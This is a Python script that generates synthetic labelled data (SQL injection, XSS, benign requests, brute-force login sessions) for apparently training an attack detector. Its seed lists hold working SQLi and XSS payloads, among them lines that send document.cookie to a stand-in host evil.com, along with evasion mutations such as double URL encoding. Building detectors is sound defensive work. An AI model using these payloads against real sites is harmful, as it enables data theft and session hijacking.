"""Generate starter raw data:
  data/01_raw/csv/synthetic_payloads.csv       payload,label,group   (normal / sqli / xss)
  data/01_raw/sessions/synthetic_sessions.csv  BF_FEATURES...,label  (normal / bruteforce)

shortcut: seed payloads + mutations and simulated login sessions only prove the pipeline runs;
for reported results add real data (CSIC 2010 to 01_raw/csic, Kaggle/SecLists CSVs to 01_raw/csv,
sessions aggregated from real login logs, e.g. Hydra vs DVWA, to 01_raw/sessions).
"""
import random
import urllib.parse

import pandas as pd

from src.config import ROOT, load_config
from src.features.behavior_features import BF_FEATURES, bf_features

SQLI = [
    "' or '1'='1", "' or 1=1-- -", "admin'--", "admin' #",
    "1' union select null,username,password from users-- -", "1 union all select 1,2,3",
    "' and sleep(5)-- -", "1' and extractvalue(1,concat(0x7e,version()))-- -",
    "'; drop table users;--", "1' order by 3-- -", '" or ""="',
    "1 and 1=2 union select table_name from information_schema.tables",
    "' or benchmark(1000000,md5(1))#", "1; waitfor delay '0:0:5'--", "' having 1=1--",
    "1' and substring(@@version,1,1)='5", "') or ('a'='a",
    "1' and (select count(*) from users)>0-- -", "' union select load_file('/etc/passwd')-- -",
    "1 or pg_sleep(5)--", "' or 'x'='x' /*",
    "-1' union select 1,group_concat(schema_name) from information_schema.schemata-- -",
    "1' and updatexml(1,concat(0x7e,user()),1)-- -", "' or exists(select * from users)-- -",
    "1' and ascii(substr((select database()),1,1))>64-- -", "' or 1 like 1-- -",
    "1)) or ((1=1", "'||(select password from users limit 1)||'",
]
XSS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg onload=alert(document.cookie)>", "\"><script>alert('xss')</script>",
    "javascript:alert(1)", "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
    '<a href="javascript:alert(1)">click</a>', "'><img src=1 onerror=prompt(1)>",
    "<details open ontoggle=alert(1)>", "<input autofocus onfocus=alert(1)>",
    "<script src=//evil.com/x.js></script>", "<svg><script>alert(1)</script>",
    "<math><mtext><img src=x onerror=alert(1)>", '<div style="background:url(javascript:alert(1))">',
    "<scr<script>ipt>alert(1)</script>", "<img src=x onerror=fetch('//evil.com?c='+document.cookie)>",
    "<video><source onerror=alert(1)>", "<object data=javascript:alert(1)>",
    '"onmouseover="alert(1)', "<marquee onstart=alert(1)>",
    "<svg/onload=eval(atob('YWxlcnQoMSk='))>", "<img src=\"x\" onerror=\"window.location='//evil.com'\">",
    "<body onpageshow=confirm(1)>", "<audio src=x onerror=alert(1)>", "<embed src=javascript:alert(1)>",
    "<form action=javascript:alert(1)><input type=submit>",
]
# Hard negatives: look suspicious but are legitimate, keeps false positives down.
NORMAL_FIXED = [
    "O'Brien", "how to select a database", "I <3 this product", "union of two sets math",
    "Drop table design ideas", "script writing course", "giá 1=1 triệu?", "rock'n'roll",
    "a < b and c > d", "SELECT plan premium", "Tom & Jerry", "100% cotton", "C# vs C++",
    "where is my order #1234", "it's ok", "email me at a@b.com", "x=1;y=2",
]
WORDS = ("áo thun nam giày nữ điện thoại laptop sách học python giá rẻ khuyến mãi hà nội "
         "hồ chí minh order shipping review best cheap new phone shoes book blue red size "
         "nguyễn văn an trần thị bình lê hoàng địa chỉ đường quận").split()
# Benign form posts shaped like the lab apps (DVWA, Juice Shop). Academic datasets have none of these,
# and without them the model flags ordinary logins as anomalous (CSIC's attacks are mostly form posts).
# shortcut: templates only; replace with captured benign traffic from the lab (data/01_raw/captured).
FORMS = [
    "/login.php username={user}&password={pw}&Login=Login&user_token={hex}",
    "/login username={user}&password={pw}",
    "/rest/user/login {{\"email\":\"{user}@gmail.com\",\"password\":\"{pw}\"}}",
    "/api/Users {{\"email\":\"{user}@juice-sh.op\",\"password\":\"{pw}\",\"passwordRepeat\":\"{pw}\"}}",
    "/vulnerabilities/exec/ ip=192.168.1.{n}&Submit=Submit",
    "/vulnerabilities/sqli/?id={n}&Submit=Submit",
    "/vulnerabilities/xss_r/?name={user}",
    "/vulnerabilities/xss_s/ txtName={user}&mtxMessage={text}&btnSign=Sign+Guestbook",
    "/vulnerabilities/fi/?page=file{n}.php",
    "/vulnerabilities/csrf/?password_new={pw}&password_conf={pw}&Change=Change",
    "/rest/products/search?q={word}",
    "/api/Feedbacks {{\"comment\":\"{text}\",\"rating\":{n}}}",
    "/security.php security=low&seclev_submit=Submit&user_token={hex}",
]
PATHS = ["/search", "/products", "/login", "/user/profile", "/cart/add", "/api/v1/items", "/comment"]
PARAMS = ["q", "id", "name", "user", "search", "comment", "page", "email", "category"]


def _wrap(rng, value):
    return f"{rng.choice(PATHS)}?{rng.choice(PARAMS)}={value}"


def _mutate(rng, p, kind):
    if rng.random() < 0.5:
        p = "".join(c.upper() if rng.random() < 0.5 else c for c in p)
    if kind == "sqli" and rng.random() < 0.3:
        p = p.replace(" ", rng.choice(["/**/", "+", "%20"]))
    r = rng.random()
    if r < 0.3:
        p = urllib.parse.quote(p)
    elif r < 0.4:
        p = urllib.parse.quote(urllib.parse.quote(p))
    return p


def _normal_value(rng):
    r = rng.random()
    if r < 0.15:
        return rng.choice(NORMAL_FIXED)
    if r < 0.3:
        return str(rng.randint(1, 99999))
    if r < 0.4:
        return f"{rng.choice(WORDS)}{rng.randint(1, 999)}@gmail.com"
    v = " ".join(rng.choices(WORDS, k=rng.randint(1, 6)))
    return urllib.parse.quote_plus(v) if rng.random() < 0.4 else v


def _normal_form(rng):
    pw = "".join(rng.choices("abcdefghijkmnpqrstuvwxyzABCDEFGHJKLMNPQRSTUVWXYZ23456789@#!._", k=rng.randint(1, 14)))
    return rng.choice(FORMS).format(
        user=rng.choice(["admin", "gordonb", "pablo", "smithy", "1337", "an", "binh"]) + rng.choice(["", str(rng.randint(1, 99))]),
        pw=rng.choice(["password", "abc123", "letmein", "charley", pw]), hex="%032x" % rng.getrandbits(128),
        n=rng.randint(1, 254), word=rng.choice(WORDS), text=" ".join(rng.choices(WORDS, k=rng.randint(2, 10))))


def make_payloads(rng, per_seed, n_normal) -> pd.DataFrame:
    rows = [(_wrap(rng, _mutate(rng, seed, kind)), kind, f"{kind}_{i}")
            for kind, seeds in (("sqli", SQLI), ("xss", XSS))
            for i, seed in enumerate(seeds) for _ in range(per_seed)]
    rows += [(_wrap(rng, _normal_value(rng)), "normal", f"normal_{i}") for i in range(n_normal)]
    rows += [(_normal_form(rng), "normal", f"form_{i}") for i in range(n_normal // 2)]
    return pd.DataFrame(rows, columns=["payload", "label", "group"])


def make_session(rng, kind, window):
    """One IP's window of events [ts, is_login, failed, user]."""
    ev, t = [], 0.0
    user = rng.choice(["admin", "an", "binh", "root"])
    if kind == "normal":
        for _ in range(rng.randint(1, 40)):
            t += rng.uniform(0.5, 5)
            ev.append([t, False, False, ""])
        for j in range(rng.choice([0, 1, 1, 1, 2, 3, 4, 5])):  # incl. a user who forgot the password
            t += rng.uniform(3, 15)
            ev.append([t, True, j < 3 and rng.random() < 0.6, user])
    else:
        style = rng.choice(["fast", "slow", "stuffing"])
        n, gap = {"fast": (rng.randint(15, 200), (0.05, 1)),
                  "slow": (rng.randint(6, 10), (5, 9)),
                  "stuffing": (rng.randint(10, 80), (0.2, 3))}[style]
        for _ in range(n):
            t += rng.uniform(*gap)
            u = f"user{rng.randint(1, 10000)}" if style == "stuffing" else user
            ev.append([t, True, rng.random() < 0.97, u])
    return [e for e in ev if e[0] <= window]


def make_sessions(rng, n_normal, n_brute, window) -> pd.DataFrame:
    rows = [bf_features(make_session(rng, k, window), window) + [k]
            for k, n in (("normal", n_normal), ("bruteforce", n_brute)) for _ in range(n)]
    return pd.DataFrame(rows, columns=BF_FEATURES + ["label"])


def main():
    cfg = load_config("data_config")
    s = cfg["synthetic"]
    window = load_config("feature_config")["bruteforce"]["window_sec"]
    rng = random.Random(s["seed"])
    raw = ROOT / cfg["raw_dir"]
    (raw / "csv").mkdir(parents=True, exist_ok=True)
    (raw / "sessions").mkdir(parents=True, exist_ok=True)
    p = make_payloads(rng, s["per_seed"], s["n_normal"])
    p.to_csv(raw / "csv" / "synthetic_payloads.csv", index=False)
    ss = make_sessions(rng, s["n_sessions_normal"], s["n_sessions_brute"], window)
    ss.to_csv(raw / "sessions" / "synthetic_sessions.csv", index=False)
    print(f"synthetic: {len(p)} payloads, {len(ss)} sessions -> {raw}")


if __name__ == "__main__":
    main()
